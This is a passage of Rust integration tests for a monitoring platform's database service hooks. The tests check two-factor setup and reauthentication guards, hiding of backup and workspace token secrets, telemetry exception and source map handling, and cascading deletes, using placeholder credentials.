    let p2_state = ProbePendingWork::from_json_str(&p2_raw)
        .ok_or("probe-pending-work:<probe2> must be valid ProbePendingWork JSON")?;
    assert_eq!(p2_state.flags.get(probe_feature::MONITORS), Some(&true));
    assert!(p2_state.marked_at_ms.contains_key(probe_feature::MONITORS));

    let p1_switch_raw = h
        .cache
        .get(&p1_hint_key)
        .await?
        .ok_or("missing probe-pending-work:<probe1> hint after probe switch")?;
    let p1_switch_state = ProbePendingWork::from_json_str(&p1_switch_raw)
        .ok_or("probe-pending-work:<probe1> must be valid ProbePendingWork JSON")?;
    assert_eq!(
        p1_switch_state.flags.get(probe_feature::MONITORS),
        Some(&true)
    );

    let _ = h.cache.delete(&p1_hint_key).await;
    let _ = h.cache.delete(&p2_hint_key).await;

    Ok(())
}

// ---------------------------------------------------------------------------
// 8. UserTotpAuth
// ---------------------------------------------------------------------------

#[tokio::test]
async fn user_totp_auth_secret_generation_read_hiding_and_last_method_guard() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("UserTotpAuth")?;
    let root = InteractionProps::root();

    let mut alice_props = InteractionProps::for_user(h.user_id.to_string(), None::<String>);
    alice_props.user_global_access_permission = Some(ou_db_pg::UserGlobalAccessPermission {
        project_ids: vec![h.project_id.to_string()],
        global_permissions: vec!["CurrentUser".to_string(), "User".to_string()],
    });

    // Non-root create without a session is refused with BadData.
    let no_session_create = h
        .service
        .create(
            tbl,
            row(json!({ "name": "No Session Auth" })),
            &alice_props,
            vec![],
        )
        .await;
    assert!(matches!(no_session_create, Err(DbError::BadData(_))));

    // Non-root create with a session but without confirmed reauth returns ReauthenticationRequired.
    let alice_session_id = Uuid::new_v4().to_string();
    alice_props.session_id = Some(alice_session_id.clone());
    let unconfirmed_create = h
        .service
        .create(
            tbl,
            row(json!({ "name": "Unconfirmed Auth" })),
            &alice_props,
            vec![],
        )
        .await;
    assert_eq!(
        unconfirmed_create.err(),
        Some(DbError::ReauthenticationRequired {
            message: "Confirm it's you before you change how you sign in, then try again."
                .to_string(),
            purpose: "OwnSignIn".to_string(),
        })
    );

    // Seed confirmed reauthentication for Alice's session.
    let alice_reauth_key = format!(
        "reauthentication:confirmed:{}",
        alice_session_id.to_ascii_lowercase()
    );
    h.cache
        .set(
            &alice_reauth_key,
            json!({
                "userId": h.user_id.to_string().to_ascii_lowercase(),
                "confirmedAt": Utc::now().timestamp_millis(),
            })
            .to_string(),
            Duration::from_secs(600),
        )
        .await?;

    // Non-root create generates base32 secret & otpauth URL, forces isVerified = false
    let created = h
        .service
        .create(
            tbl,
            row(json!({ "name": "Phone Authenticator", "isVerified": true })),
            &alice_props,
            vec![],
        )
        .await?;
    let totp_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing totp _id")?,
    )?;
    assert_eq!(created.record.get("isVerified"), Some(&Value::Bool(false)));
    let otp_url = created
        .record
        .get("twoFactorOtpUrl")
        .and_then(Value::as_str)
        .ok_or("missing twoFactorOtpUrl")?;
    assert!(otp_url.starts_with("otpauth://totp/OneUptime"));
    assert!(otp_url.contains("issuer=OneUptime"));

    // Only that answer shows the address: no session of the owner reads it, or the secret, again
    let owner_unverified = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": totp_id.to_string() })),
            Some(&row(
                json!({ "_id": true, "twoFactorOtpUrl": true, "twoFactorSecret": true }),
            )),
            None,
            0,
            1,
            &alice_props,
            false,
        )
        .await?;
    let urow = owner_unverified.rows.first().ok_or("missing totp row")?;
    assert!(!urow.contains_key("twoFactorSecret"));
    assert!(!urow.contains_key("twoFactorOtpUrl"));

    // Master admin viewing ANOTHER user's row gets neither twoFactorSecret nor twoFactorOtpUrl
    let other_admin = InteractionProps::master_admin(Some(h.other_user_id.to_string()));
    let admin_view = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": totp_id.to_string() })),
            Some(&row(
                json!({ "_id": true, "twoFactorOtpUrl": true, "twoFactorSecret": true }),
            )),
            None,
            0,
            1,
            &other_admin,
            false,
        )
        .await?;
    let arow = admin_view.rows.first().ok_or("missing admin totp row")?;
    assert!(!arow.contains_key("twoFactorSecret"));
    assert!(!arow.contains_key("twoFactorOtpUrl"));

    // Non-root cannot directly update isVerified or secret (test with master_admin since
    // column ACL blocks regular user update before hook)
    let mut admin_self = InteractionProps::master_admin(Some(h.user_id.to_string()));
    let bad_upd = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(
                totp_id,
                row(json!({ "isVerified": true })),
                admin_self.clone(),
            ),
        )
        .await;
    assert!(matches!(bad_upd, Err(DbError::NotAuthorized(_))));

    // Master admin updating a non-protected field requires AdminChange reauthentication.
    let admin_session_id = Uuid::new_v4().to_string();
    admin_self.session_id = Some(admin_session_id.clone());
    let unconfirmed_admin_upd = h
        .service
        .update_by(
            tbl,
            UpdateBy::by_id(
                totp_id,
                row(json!({ "name": "Renamed Authenticator" })),
                admin_self.clone(),
            ),
        )
        .await;
    assert_eq!(
        unconfirmed_admin_upd.err(),
        Some(DbError::ReauthenticationRequired {
            message: "Confirm it's you before you make this change, then try again.".to_string(),
            purpose: "AdminChange".to_string(),
        })
    );
    h.cache
        .set(
            &format!(
                "reauthentication:confirmed:{}",
                admin_session_id.to_ascii_lowercase()
            ),
            json!({
                "userId": h.user_id.to_string().to_ascii_lowercase(),
                "confirmedAt": Utc::now().timestamp_millis(),
            })
            .to_string(),
            Duration::from_secs(600),
        )
        .await?;
    assert_eq!(
        h.service
            .update_by(
                tbl,
                UpdateBy::by_id(
                    totp_id,
                    row(json!({ "name": "Renamed Authenticator" })),
                    admin_self,
                ),
            )
            .await?,
        1
    );

    // Root sets isVerified = true -> automatically clears twoFactorOtpUrl to ""
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(totp_id, row(json!({ "isVerified": true })), root.clone()),
        )
        .await?;
    let (cleared_url,): (String,) =
        sqlx::query_as("SELECT \"twoFactorOtpUrl\" FROM \"UserTotpAuth\" WHERE _id = $1")
            .bind(totp_id)
            .fetch_one(&pool)
            .await?;
    assert_eq!(cleared_url, "");

    // Turn on User.enableTwoFactorAuth -> deleting sole verified method is refused!
    sqlx::query("UPDATE \"User\" SET \"enableTwoFactorAuth\" = true WHERE _id = $1")
        .bind(h.user_id)
        .execute(&pool)
        .await?;

    let del_last = h
        .service
        .delete_by(tbl, DeleteBy::by_id(totp_id, alice_props.clone()))
        .await;
    assert!(matches!(
        del_last,
        Err(DbError::BadData(msg)) if msg.contains("last verified two-factor")
    ));

    // Deleting an unverified TOTP row does NOT require confirmed reauthentication.
    let unverified_row = h
        .service
        .create(
            tbl,
            row(json!({ "name": "Unfinished Setup" })),
            &alice_props,
            vec![],
        )
        .await?;
    let unverified_id = Uuid::parse_str(
        unverified_row
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing unverified totp _id")?,
    )?;
    h.cache.delete(&alice_reauth_key).await?;
    assert_eq!(
        h.service
            .delete_by(tbl, DeleteBy::by_id(unverified_id, alice_props.clone()))
            .await?,
        1
    );

    // Re-confirm Alice, add a second verified TOTP method, then verify deleting the first
    // verified method requires OwnSignIn reauthentication.
    h.cache
        .set(
            &alice_reauth_key,
            json!({
                "userId": h.user_id.to_string().to_ascii_lowercase(),
                "confirmedAt": Utc::now().timestamp_millis(),
            })
            .to_string(),
            Duration::from_secs(600),
        )
        .await?;
    let second = h
        .service
        .create(
            tbl,
            row(json!({ "name": "Backup Key" })),
            &alice_props,
            vec![],
        )
        .await?;
    let second_id = Uuid::parse_str(
        second
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing second totp _id")?,
    )?;
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(second_id, row(json!({ "isVerified": true })), root),
        )
        .await?;

    // Clearing reauth blocks deleting a verified method.
    h.cache.delete(&alice_reauth_key).await?;
    assert_eq!(
        h.service
            .delete_by(tbl, DeleteBy::by_id(totp_id, alice_props.clone()))
            .await
            .err(),
        Some(DbError::ReauthenticationRequired {
            message: "Confirm it's you before you change how you sign in, then try again."
                .to_string(),
            purpose: "OwnSignIn".to_string(),
        })
    );

    // Re-confirming allows deleting the first verified method.
    h.cache
        .set(
            &alice_reauth_key,
            json!({
                "userId": h.user_id.to_string().to_ascii_lowercase(),
                "confirmedAt": Utc::now().timestamp_millis(),
            })
            .to_string(),
            Duration::from_secs(600),
        )
        .await?;
    assert_eq!(
        h.service
            .delete_by(tbl, DeleteBy::by_id(totp_id, alice_props))
            .await?,
        1
    );

    Ok(())
}

// ---------------------------------------------------------------------------
// 9. BackupSetting
// ---------------------------------------------------------------------------

#[tokio::test]
async fn backup_setting_singleton_validation_secrets_and_schedule_recompute() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("BackupSetting")?;
    let admin = InteractionProps::master_admin(Some(h.user_id.to_string()));
    let owner = owner_props(&h);

    // Non-admin create refused
    assert!(matches!(
        h.service
            .create(tbl, row(json!({ "destinationType": "s3" })), &owner, vec![],)
            .await,
        Err(DbError::NotAuthorized(_))
    ));

    // Non-root bookkeeping column refused
    assert!(matches!(
        h.service
            .create(
                tbl,
                row(json!({
                    "destinationType": "s3",
                    "nextBackupAt": "2030-01-01T00:00:00Z"
                })),
                &admin,
                vec![],
            )
            .await,
        Err(DbError::BadData(_))
    ));

    // Invalid timeOfDay / dayOfWeek / retentionInDays / frequency / destinationType refused
    for bad in [
        json!({ "destinationType": "ftp" }),
        json!({ "destinationType": "s3", "frequency": "monthly" }),
        json!({ "destinationType": "s3", "timeOfDay": "25:99" }),
        json!({ "destinationType": "s3", "dayOfWeek": 9 }),
        json!({ "destinationType": "s3", "retentionInDays": 0 }),
    ] {
        assert!(matches!(
            h.service.create(tbl, row(bad), &admin, vec![]).await,
            Err(DbError::BadData(_))
        ));
    }

    // Valid master admin create sets defaults and computes nextBackupAt
    let created = h
        .service
        .create(
            tbl,
            row(json!({
                "destinationType": "s3",
                "frequency": "daily",
                "timeOfDay": "03:30",
                "retentionInDays": 45,
                "config": {
                    "bucket": "oneuptime-backups-test",
                    "region": "us-east-1",
                    "accessKeyId": "AKIAIOSFODNN7EXAMPLE"
                },
                "secrets": "{\"secretAccessKey\":\"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\"}"
            })),
            &admin,
            vec![],
        )
        .await?;
    let bs_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing bs _id")?,
    )?;
    assert_eq!(created.record.get("isEnabled"), Some(&Value::Bool(true)));
    assert_eq!(
        created.record.get("includesClickhouse"),
        Some(&Value::Bool(true))
    );
    assert!(created
        .record
        .get("nextBackupAt")
        .is_some_and(|v| !v.is_null()));

    // Singleton guard refuses second row
    assert!(matches!(
        h.service
            .create(
                tbl,
                row(json!({ "destinationType": "s3" })),
                &admin,
                vec![],
            )
            .await,
        Err(DbError::BadData(msg)) if msg.contains("Backups are already set up.")
    ));

    // Non-root find strips secrets
    let admin_found = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": bs_id.to_string() })),
            Some(&row(
                json!({ "_id": true, "destinationType": true, "secrets": true }),
            )),
            None,
            0,
            1,
            &admin,
            false,
        )
        .await?;
    assert!(!admin_found
        .rows
        .first()
        .ok_or("missing bs row")?
        .contains_key("secrets"));

    // Seed nextDrillAt, then update schedule -> recomputes nextBackupAt & clears nextDrillAt
    sqlx::query("UPDATE \"BackupSetting\" SET \"nextDrillAt\" = now() WHERE _id = $1")
        .bind(bs_id)
        .execute(&pool)
        .await?;
    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                bs_id,
                row(json!({ "frequency": "weekly", "dayOfWeek": 3 })),
                admin,
            ),
        )
        .await?;
    let (next_backup, next_drill): (
        Option<chrono::DateTime<chrono::Utc>>,
        Option<chrono::DateTime<chrono::Utc>>,
    ) = sqlx::query_as(
        "SELECT \"nextBackupAt\", \"nextDrillAt\" FROM \"BackupSetting\" WHERE _id = $1",
    )
    .bind(bs_id)
    .fetch_one(&pool)
    .await?;
    assert!(next_backup.is_some());
    assert!(next_drill.is_none());

    Ok(())
}

// ---------------------------------------------------------------------------
// 10 & 11. DataAlert & MetricType
// ---------------------------------------------------------------------------

#[tokio::test]
async fn data_alert_and_metric_type_hooks() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let root = InteractionProps::root();
    let owner = owner_props(&h);

    // DataAlert requires alertId on create
    let da_tbl = table("DataAlert")?;
    let missing_alert = h
        .service
        .create(
            da_tbl,
            row(json!({ "projectId": h.project_id.to_string() })),
            &root,
            vec![],
        )
        .await;
    assert!(matches!(missing_alert, Err(DbError::BadData(_))));

    // Seed an Alert so FK succeeds
    let alert_state_id = Uuid::new_v4();
    let alert_sev_id = Uuid::new_v4();
    let alert_id = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"AlertState\" (_id, version, \"projectId\", name, color, \"order\", \"isCreatedState\") \
         VALUES ($1, 1, $2, 'Fired', '#ff0000', 1, true)",
    )
    .bind(alert_state_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;
    sqlx::query(
        "INSERT INTO \"AlertSeverity\" (_id, version, \"projectId\", name, slug, color, \"order\") \
         VALUES ($1, 1, $2, 'High', 'high', '#ff0000', 1)",
    )
    .bind(alert_sev_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;
    sqlx::query(
        "INSERT INTO \"Alert\" (_id, version, \"projectId\", title, \"currentAlertStateId\", \"alertSeverityId\") \
         VALUES ($1, 1, $2, 'Freshness lag', $3, $4)",
    )
    .bind(alert_id)
    .bind(h.project_id)
    .bind(alert_state_id)
    .bind(alert_sev_id)
    .execute(&pool)
    .await?;

    let da_created = h
        .service
        .create(
            da_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "alertId": alert_id.to_string()
            })),
            &root,
            vec![],
        )
        .await?;
    assert!(da_created.record.get("_id").is_some());

    // MetricType bumps Valkey generation key on create, update, and delete
    let mt_tbl = table("MetricType")?;
    let gen_key = format_cache_key(
        METRIC_TYPE_CATALOG_GENERATION_NAMESPACE,
        &h.project_id.to_string(),
    );
    let _ = h.cache.delete(&gen_key).await;

    let mt = h
        .service
        .create(
            mt_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "name": "http.server.duration"
            })),
            &owner,
            vec![],
        )
        .await?;
    let mt_id = Uuid::parse_str(
        mt.record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing mt _id")?,
    )?;
    let tok1 = h
        .cache
        .get(&gen_key)
        .await?
        .ok_or("expected generation token after MetricType create")?;

    h.service
        .update_by(
            mt_tbl,
            UpdateBy::by_id(mt_id, row(json!({ "unit": "ms" })), owner.clone()),
        )
        .await?;
    let tok2 = h
        .cache
        .get(&gen_key)
        .await?
        .ok_or("expected generation token after MetricType update")?;
    assert_ne!(tok1, tok2);

    h.service
        .delete_by(mt_tbl, DeleteBy::by_id(mt_id, owner))
        .await?;
    let tok3 = h
        .cache
        .get(&gen_key)
        .await?
        .ok_or("expected generation token after MetricType delete")?;
    assert_ne!(tok2, tok3);
    let _ = h.cache.delete(&gen_key).await;

    Ok(())
}

// ---------------------------------------------------------------------------
// 12. TelemetryException
// ---------------------------------------------------------------------------

#[tokio::test]
async fn telemetry_exception_hide_merged_stamps_activities_and_cache_bump() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("TelemetryException")?;
    let root = InteractionProps::root();
    let owner = owner_props(&h);

    let entity_id = Uuid::new_v4();
    let primary_exc = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "primaryEntityId": entity_id.to_string(),
                "message": "NullPointerException",
                "fingerprint": "fp-primary"
            })),
            &root,
            vec![],
        )
        .await?;
    let primary_id = Uuid::parse_str(
        primary_exc
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing primary exc _id")?,
    )?;

    let merged_exc = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "primaryEntityId": entity_id.to_string(),
                "message": "NullPointerException dup",
                "fingerprint": "fp-merged",
                "mergedIntoTelemetryExceptionId": primary_id.to_string()
            })),
            &root,
            vec![],
        )
        .await?;
    let merged_id = Uuid::parse_str(
        merged_exc
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing merged exc _id")?,
    )?;

    // Default find & count hide merged_exc
    let list = h
        .service
        .find_by(
            tbl,
            row(json!({ "projectId": h.project_id.to_string() })),
            Some(&row(json!({ "_id": true }))),
            None,
            0,
            50,
            &owner,
            false,
        )
        .await?;
    assert_eq!(list.rows.len(), 1);
    assert_eq!(
        h.service
            .count_by(
                tbl,
                row(json!({ "projectId": h.project_id.to_string() })),
                None,
                &owner,
                false
            )
            .await?
            .count,
        1
    );

    // Explicit query by _id or mergedIntoTelemetryExceptionId DOES find merged_exc
    let by_id = h
        .service
        .find_by(
            tbl,
            row(json!({ "_id": merged_id.to_string() })),
            Some(&row(json!({ "_id": true }))),
            None,
            0,
            10,
            &owner,
            false,
        )
        .await?;
    assert_eq!(by_id.rows.len(), 1);

    // Resolving, archiving, and assigning stamps columns, writes TelemetryExceptionActivity rows,
    // and bumps Valkey groupFingerprints generation!
    let gen_key = format_cache_key(
        GROUP_FINGERPRINTS_GENERATION_NAMESPACE,
        &h.project_id.to_string(),
    );
    let _ = h.cache.delete(&gen_key).await;

    h.service
        .update_by(
            tbl,
            UpdateBy::by_id(
                primary_id,
                row(json!({
                    "isResolved": true,
                    "isArchived": true,
                    "assignToUserId": h.user_id.to_string()
                })),
                owner.clone(),
            ),
        )
        .await?;

    let (resolved_by, archived_by): (Option<Uuid>, Option<Uuid>) = sqlx::query_as(
        "SELECT \"markedAsResolvedByUserId\", \"markedAsArchivedByUserId\" FROM \"TelemetryException\" WHERE _id = $1",
    )
    .bind(primary_id)
    .fetch_one(&pool)
    .await?;
    assert_eq!(resolved_by, Some(h.user_id));
    assert_eq!(archived_by, Some(h.user_id));

    let activities: Vec<(String,)> = sqlx::query_as(
        "SELECT \"activityType\" FROM \"TelemetryExceptionActivity\" WHERE \"telemetryExceptionId\" = $1 ORDER BY \"activityType\"",
    )
    .bind(primary_id)
    .fetch_all(&pool)
    .await?;
    let types: Vec<&str> = activities.iter().map(|(t,)| t.as_str()).collect();
    assert_eq!(types, vec!["Archived", "Assigned", "Resolved"]);

    let tok1 = h
        .cache
        .get(&gen_key)
        .await?
        .ok_or("expected groupFingerprints bump on update")?;

    // Deleting bumps generation again
    h.service
        .delete_by(tbl, DeleteBy::by_id(primary_id, owner))
        .await?;
    let tok2 = h
        .cache
        .get(&gen_key)
        .await?
        .ok_or("expected groupFingerprints bump on delete")?;
    assert_ne!(tok1, tok2);
    let _ = h.cache.delete(&gen_key).await;

    Ok(())
}

// ---------------------------------------------------------------------------
// 13. TelemetrySourceMap
// ---------------------------------------------------------------------------

#[tokio::test]
async fn telemetry_source_map_validation_storage_hydration_and_cleanup() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("TelemetrySourceMap")?;
    let owner = owner_props(&h);

    let service_id = Uuid::new_v4();
    sqlx::query(
        "INSERT INTO \"Service\" (_id, version, \"projectId\", name, slug) VALUES ($1, 1, $2, 'web-app', 'web-app')",
    )
    .bind(service_id)
    .bind(h.project_id)
    .execute(&pool)
    .await?;

    // Invalid payloads rejected
    for bad in [
        json!({ "projectId": h.project_id.to_string(), "serviceId": service_id.to_string(), "serviceVersion": "1.0.0", "bundlePath": "app.js", "content": "" }),
        json!({ "projectId": h.project_id.to_string(), "serviceId": service_id.to_string(), "serviceVersion": "1.0.0", "bundlePath": "app.js", "content": "not json" }),
        json!({ "projectId": h.project_id.to_string(), "serviceId": service_id.to_string(), "serviceVersion": "1.0.0", "bundlePath": "app.js", "content": "{\"version\":2,\"mappings\":\"AAAA\"}" }),
        json!({ "projectId": h.project_id.to_string(), "serviceId": service_id.to_string(), "serviceVersion": "1.0.0", "bundlePath": "app.js", "content": "{\"version\":3}" }),
    ] {
        assert!(matches!(
            h.service.create(tbl, row(bad), &owner, vec![]).await,
            Err(DbError::BadData(_))
        ));
    }

    // Valid source map v3 -> strips inline content, stores compressed blob in
    // TelemetrySourceMapContent, returns full content on create response
    let sm_content = json!({
        "version": 3,
        "file": "app.min.js",
        "sources": ["src/index.ts"],
        "names": ["main"],
        "mappings": "AAAA,SAASA"
    })
    .to_string();

    let created = h
        .service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "serviceId": service_id.to_string(),
                "serviceVersion": "1.0.0",
                "bundlePath": "dist/app.min.js",
                "content": sm_content
            })),
            &owner,
            vec![],
        )
        .await?;
    let sm_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing sm _id")?,
    )?;
    assert_eq!(
        created.record.get("content").and_then(Value::as_str),
        Some(sm_content.as_str())
    );
    assert_eq!(
        created.record.get("sizeInBytes").and_then(Value::as_i64),
        Some(sm_content.len() as i64)
    );

    // Inline content column in TelemetrySourceMap is NULL; blob exists in TelemetrySourceMapContent
    let (inline_content, hash): (Option<String>, Option<String>) = sqlx::query_as(
        "SELECT content, \"contentHash\" FROM \"TelemetrySourceMap\" WHERE _id = $1",
    )
    .bind(sm_id)
    .fetch_one(&pool)
    .await?;
    assert!(inline_content.is_none());
    let expected_hash = sha256_hex(&sm_content);
    assert_eq!(hash.as_deref(), Some(expected_hash.as_str()));

    let blobs: Vec<(Vec<u8>, i32)> = sqlx::query_as(
        "SELECT \"compressedContent\", \"sizeInBytes\" FROM \"TelemetrySourceMapContent\" WHERE \"contentHash\" = $1",
    )
    .bind(&expected_hash)
    .fetch_all(&pool)
    .await?;
    let [(compressed, size)] = blobs.as_slice() else {
        return Err(format!("{} blobs", blobs.len()).into());
    };
    assert_eq!(
        inflate_source_map_brotli(compressed, usize::try_from(*size)?)?,
        sm_content
    );

    // find_by re-hydrates & inflates content transparently when requested, whether the columns it
    // is found by are not named or said to be left out.
    for left_out in [None, Some(json!(false)), Some(Value::Null)] {
        let mut select = row(json!({ "_id": true, "bundlePath": true, "content": true }));
        let found_by = ["projectId", "serviceId", "contentHash"];
        for column in found_by {
            select.extend(left_out.clone().map(|value| (column.to_string(), value)));
        }
        let found = h
            .service
            .find_by(
                tbl,
                row(json!({ "_id": sm_id.to_string() })),
                Some(&select),
                None,
                0,
                1,
                &owner,
                false,
            )
            .await?;
        let hydrated = found.rows.first().ok_or("missing hydrated map")?;
        assert_eq!(
            hydrated.get("content").and_then(Value::as_str),
            Some(sm_content.as_str()),
            "{left_out:?}"
        );
        for column in found_by {
            assert_eq!(hydrated.get(column), None, "{left_out:?}");
        }
    }

    // Deleting the sole referencing TelemetrySourceMap cleans up TelemetrySourceMapContent!
    h.service
        .delete_by(tbl, DeleteBy::by_id(sm_id, owner.clone()))
        .await?;
    let (remaining_blobs,): (i64,) = sqlx::query_as(
        "SELECT COUNT(*) FROM \"TelemetrySourceMapContent\" WHERE \"contentHash\" = $1",
    )
    .bind(&expected_hash)
    .fetch_one(&pool)
    .await?;
    assert_eq!(remaining_blobs, 0);

    // Verify per-release ceiling using custom-limit TelemetrySourceMapHooks
    let mut custom_registry = PgHookRegistry::new();
    custom_registry.register(
        "TelemetrySourceMap",
        Arc::new(TelemetrySourceMapHooks::with_limits(
            Some(pool.clone()),
            1024,
            1,
        )),
    )?;
    let custom_service = PgService::new(
        Arc::new(SqlxPgExecutor::new(pool.clone(), None)),
        PgServiceConfig {
            hooks: custom_registry,
            ..PgServiceConfig::default()
        },
    );

    custom_service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "serviceId": service_id.to_string(),
                "serviceVersion": "2.0.0",
                "bundlePath": "a.js",
                "content": sm_content
            })),
            &owner,
            vec![],
        )
        .await?;

    // Second distinct bundle in same release exceeds limit=1
    let over_limit = custom_service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "serviceId": service_id.to_string(),
                "serviceVersion": "2.0.0",
                "bundlePath": "b.js",
                "content": sm_content
            })),
            &owner,
            vec![],
        )
        .await;
    assert!(matches!(
        over_limit,
        Err(DbError::BadData(msg)) if msg.contains("limit of 1 per release")
    ));

    // Content exceeding size limit=1024 bytes is rejected
    let big_content = format!("{{\"version\":3,\"mappings\":\"{}\"}}", "A".repeat(2000));
    let too_big = custom_service
        .create(
            tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "serviceId": service_id.to_string(),
                "serviceVersion": "3.0.0",
                "bundlePath": "big.js",
                "content": big_content
            })),
            &owner,
            vec![],
        )
        .await;
    assert!(matches!(too_big, Err(DbError::BadData(_))));

    Ok(())
}

// ---------------------------------------------------------------------------
// 14. WorkspaceProjectAuthToken
// ---------------------------------------------------------------------------

#[tokio::test]
async fn workspace_project_auth_token_strips_legacy_keys_for_root_and_cascades_delete() -> TestResult
{
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let proj_tok_tbl = table("WorkspaceProjectAuthToken")?;
    let user_tok_tbl = table("WorkspaceUserAuthToken")?;
    let root = InteractionProps::root();
    let owner = owner_props(&h);

    let created = h
        .service
        .create(
            proj_tok_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "authToken": "xoxb-secret-token",
                "workspaceType": "MicrosoftTeams",
                "workspaceProjectId": "tenant-123",
                "miscData": {
                    "teamName": "Engineering",
                    "appAccessToken": "legacy-secret-graph-token",
                    "appAccessTokenExpiresAt": "2030-01-01T00:00:00Z",
                    "lastAppTokenIssuedAt": "2026-01-01T00:00:00Z"
                }
            })),
            &root,
            vec![],
        )
        .await?;
    let ptok_id = Uuid::parse_str(
        created
            .record
            .get("_id")
            .and_then(Value::as_str)
            .ok_or("missing project token _id")?,
    )?;

    // Root find STILL strips legacy server-only keys from miscData while keeping teamName!
    let found_root = h
        .service
        .find_by(
            proj_tok_tbl,
            row(json!({ "_id": ptok_id.to_string() })),
            Some(&row(json!({ "_id": true, "miscData": true }))),
            None,
            0,
            1,
            &root,
            false,
        )
        .await?;
    let misc = found_root
        .rows
        .first()
        .and_then(|r| r.get("miscData"))
        .and_then(Value::as_object)
        .ok_or("missing miscData")?;
    assert_eq!(
        misc.get("teamName").and_then(Value::as_str),
        Some("Engineering")
    );
    assert!(!misc.contains_key("appAccessToken"));
    assert!(!misc.contains_key("appAccessTokenExpiresAt"));
    assert!(!misc.contains_key("lastAppTokenIssuedAt"));
    // Nor does a search tell them: the owner's finds nothing by what is left out of the answer.
    let token = json!({ "_type": "Search", "value": "legacy-secret" });
    let searched = row(json!({ "miscData": { "appAccessToken": token } }));
    let counted = h
        .service
        .count_by(proj_tok_tbl, searched, None, &owner, false)
        .await;
    let refused = counted.err().ok_or("the token was compared")?.to_string();
    assert!(refused.contains("protected column 'miscData'"), "{refused}");

    // Seed two WorkspaceUserAuthTokens: one MicrosoftTeams (should cascade), one Slack (should stay!)
    h.service
        .create(
            user_tok_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "userId": h.user_id.to_string(),
                "authToken": "teams-user-token",
                "workspaceUserId": "aad-user-1",
                "workspaceType": "MicrosoftTeams",
                "miscData": {}
            })),
            &root,
            vec![],
        )
        .await?;
    h.service
        .create(
            user_tok_tbl,
            row(json!({
                "projectId": h.project_id.to_string(),
                "userId": h.user_id.to_string(),
                "authToken": "slack-user-token",
                "workspaceUserId": "U12345",
                "workspaceType": "Slack",
                "miscData": {}
            })),
            &root,
            vec![],
        )
        .await?;

    // Delete MicrosoftTeams WorkspaceProjectAuthToken -> cascades delete to MicrosoftTeams user token only!
    assert_eq!(
        h.service
            .delete_by(proj_tok_tbl, DeleteBy::by_id(ptok_id, owner))
            .await?,
        1
    );

    let teams_remaining = h
        .service
        .count_by(
            user_tok_tbl,
            Map::from_iter([
                ("projectId".to_string(), json!(h.project_id.to_string())),
                ("workspaceType".to_string(), json!("MicrosoftTeams")),
            ]),
            None,
            &root,
            false,
        )
        .await?
        .count;
    let slack_remaining = h
        .service
        .count_by(
            user_tok_tbl,
            Map::from_iter([
                ("projectId".to_string(), json!(h.project_id.to_string())),
                ("workspaceType".to_string(), json!("Slack")),
            ]),
            None,
            &root,
            false,
        )
        .await?
        .count;
    assert_eq!(teams_remaining, 0);
    assert_eq!(slack_remaining, 1);

    Ok(())
}

// ---------------------------------------------------------------------------
// Who decides what a project's Runners run
// ---------------------------------------------------------------------------

/// A Runner's key goes only to those who may read it, and only they choose one; only those who
/// edit Runners make a new one the project's default (`RunnerService`).
#[tokio::test]
async fn a_runners_key_and_default_are_set_and_read_only_by_those_who_may() -> TestResult {
    let (_db, pool) = ou_testkit::or_skip!(ou_db_pg::testing::fresh_pool().await?);
    let h = build_harness(&pool).await?;
    let tbl = table("Runner")?;
    let project = h.project_id.to_string();
    let member = member_props(&h, h.other_user_id, &[]);
    let create_runner_only = user_props_with_perms(
        h.other_user_id,
        h.project_id,
        vec![UserPermission::allow("CreateRunner")],
    );
    let runbook_admin = user_props_with_perms(
        h.user_id,
        h.project_id,
        vec![UserPermission::allow("RunbookAdmin")],
    );

    for (who, props) in [("member", &member), ("create runner", &create_runner_only)] {
        let as_default = h
            .service
            .create(
                tbl,
                row(json!({ "projectId": project, "name": format!("{who} default"), "isProjectDefault": true })),
                props,
